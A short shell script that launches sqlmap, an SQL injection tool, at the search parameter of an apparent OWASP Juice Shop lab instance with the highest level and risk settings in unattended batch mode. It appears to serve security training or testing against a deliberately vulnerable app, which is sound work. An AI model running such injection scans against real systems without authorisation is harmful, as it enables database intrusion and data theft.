#!/bin/sh
exec python /sqlmap/sqlmap.py \
  -u "http://juice-shop:3000/rest/products/search?q=apple" \
  -p q --dbms=sqlite --level=5 --risk=3 --batch \
  "$@"
